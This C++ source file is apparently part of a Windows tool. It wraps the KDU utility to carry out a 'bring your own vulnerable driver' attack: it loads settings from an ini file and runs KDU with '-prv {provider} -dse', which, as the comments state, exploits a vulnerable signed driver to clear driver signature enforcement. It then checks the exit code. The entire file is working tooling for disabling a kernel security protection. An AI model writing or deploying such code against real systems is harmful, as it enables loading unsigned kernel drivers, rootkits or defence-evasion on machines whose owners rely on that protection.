#include "byovd.h"

#include "util.h"

#include <cstdio>
#include <fstream>
#include <map>
#include <string>

namespace {

constexpr wchar_t kFolder[] = L"byovd";
constexpr wchar_t kIniName[] = L"byovd.ini";

/*
 * Defaults follow KDU usage directly: -prv picks the vulnerable-driver entry,
 * -dse is the switch that clears driver signature enforcement and exits. A
 * provider is a hardcoded exploit table, so the number is the only thing that
 * differs between machines - it lives in the ini, not in the binary.
 *
 * KDU's provider table is not embedded in its public source; it reads it from
 * drv64.dll next to the executable, which has to be there too.
 */
constexpr wchar_t kDefaultArguments[] = L"-prv {provider} -dse";
constexpr wchar_t kDefaultProvider[] = L"0";

std::map<std::wstring, std::wstring> ReadIni(const std::wstring& path)
{
    std::map<std::wstring, std::wstring> values;
    std::ifstream file(path.c_str());
    if (!file) {
        return values;
    }
    std::string line;
    while (std::getline(file, line)) {
        const size_t equals = line.find('=');
        if (equals == std::string::npos) {
            continue;
        }
        const std::string key = util::TrimAscii(line.substr(0, equals));
        const std::string value = util::TrimAscii(line.substr(equals + 1));
        if (key.empty()) {
            continue;
        }
        values[util::ToWide(key)] = util::ToWide(value);
    }
    return values;
}

std::wstring Trim(const std::wstring& text)
{
    size_t begin = 0;
    size_t end = text.size();
    while (begin < end && (text[begin] == L' ' || text[begin] == L'\t')) {
        begin++;
    }
    while (end > begin && (text[end - 1] == L' ' || text[end - 1] == L'\t')) {
        end--;
    }
    return text.substr(begin, end - begin);
}

std::wstring Resolve(const std::wstring& exeDirectory, const std::wstring& path)
{
    if (path.empty()) {
        return path;
    }
    const bool absolute = (path.size() > 1 && path[1] == L':') || path[0] == L'\\';
    return absolute ? path : util::JoinPath(exeDirectory, path);
}

std::wstring ReplaceAll(std::wstring text, const std::wstring& from, const std::wstring& to)
{
    if (from.empty()) {
        return text;
    }
    size_t at = 0;
    while ((at = text.find(from, at)) != std::wstring::npos) {
        text.replace(at, from.size(), to);
        at += to.size();
    }
    return text;
}

std::wstring FirstLine(const std::wstring& text)
{
    std::wstring out;
    for (const wchar_t ch : text) {
        if (ch == L'\r' || ch == L'\n') {
            if (!out.empty()) {
                break;
            }
            continue;
        }
        out.push_back(ch);
        if (out.size() > 200) {
            break;
        }
    }
    return out;
}

bool RunCapture(const std::wstring& commandLine, DWORD& code, std::string& output,
                std::wstring& error)
{
    SECURITY_ATTRIBUTES attributes{};
    attributes.nLength = sizeof(attributes);
    attributes.bInheritHandle = TRUE;

    HANDLE readEnd = nullptr;
    HANDLE writeEnd = nullptr;
    if (!CreatePipe(&readEnd, &writeEnd, &attributes, 0)) {
        error = L"CreatePipe failed: " + util::FormatWin32Error(GetLastError());
        return false;
    }
    SetHandleInformation(readEnd, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW startup{};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESTDHANDLES;
    startup.hStdOutput = writeEnd;
    startup.hStdError = writeEnd;
    startup.hStdInput = GetStdHandle(STD_INPUT_HANDLE);

    PROCESS_INFORMATION info{};
    std::wstring mutableCommand = commandLine;
    if (!CreateProcessW(nullptr, mutableCommand.data(), nullptr, nullptr, TRUE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &startup, &info)) {
        error = L"Cannot run kdu: " + util::FormatWin32Error(GetLastError());
        CloseHandle(readEnd);
        CloseHandle(writeEnd);
        return false;
    }
    CloseHandle(writeEnd);

    char buffer[4096];
    DWORD read = 0;
    while (ReadFile(readEnd, buffer, sizeof(buffer), &read, nullptr) && read > 0) {
        output.append(buffer, read);
    }

    WaitForSingleObject(info.hProcess, 60000);
    GetExitCodeProcess(info.hProcess, &code);
    CloseHandle(info.hThread);
    CloseHandle(info.hProcess);
    CloseHandle(readEnd);
    return true;
}

} // namespace

byovd::Config byovd::Load(const std::wstring& exeDirectory)
{
    Config config;
    const std::wstring folder = util::JoinPath(exeDirectory, kFolder);
    const std::map<std::wstring, std::wstring> values =
        ReadIni(util::JoinPath(folder, kIniName));

    auto pick = [&values](const wchar_t* key, const wchar_t* fallback) {
        const auto found = values.find(key);
        return found == values.end() || found->second.empty() ? std::wstring(fallback)
                                                              : found->second;
    };

    config.kdu = Resolve(exeDirectory, Trim(pick(L"kdu", L"byovd\\kdu.exe")));
    config.provider = Trim(pick(L"provider", kDefaultProvider));
    config.arguments = Trim(pick(L"arguments", kDefaultArguments));
    const std::wstring vulnerable = Trim(pick(L"vulnerable", L""));
    if (!vulnerable.empty()) {
        config.vulnerable = Resolve(exeDirectory, vulnerable);
    }

    if (!util::FileExists(config.kdu)) {
        config.missing = L"kdu.exe not found at " + config.kdu;
        return config;
    }
    /*
     * The argument template decides whether a driver file is required, so an
     * absent vulnerable binary is only an error when the template names it.
     */
    if (config.arguments.find(L"{vulnerable}") != std::wstring::npos &&
        !util::FileExists(config.vulnerable)) {
        config.missing = L"vulnerable driver not found at " +
                        (config.vulnerable.empty() ? std::wstring(L"(not configured)")
                                                   : config.vulnerable);
        return config;
    }

    config.found = true;
    return config;
}

bool byovd::Disable(const Config& config, std::wstring& error)
{
    if (!config.found) {
        error = L"BYOVD is not set up: " + config.missing;
        return false;
    }

    std::wstring arguments = config.arguments;
    arguments = ReplaceAll(arguments, L"{provider}", config.provider);
    arguments = ReplaceAll(arguments, L"{vulnerable}", util::QuoteArg(config.vulnerable));

    const std::wstring command = util::QuoteArg(config.kdu) + L" " + arguments;
    DWORD code = 0;
    std::string output;
    if (!RunCapture(command, code, output, error)) {
        return false;
    }

    const std::wstring text = util::ToWide(output);
    if (code != 0) {
        error = L"kdu exited " + std::to_wstring(code);
        const std::wstring first = FirstLine(text);
        if (!first.empty()) {
            error += L": " + first;
        }
        return false;
    }
    if (util::Verbose()) {
        util::Logf(util::Level::Info, L"  kdu: %ls", FirstLine(text).c_str());
    }
    error.clear();
    return true;
}
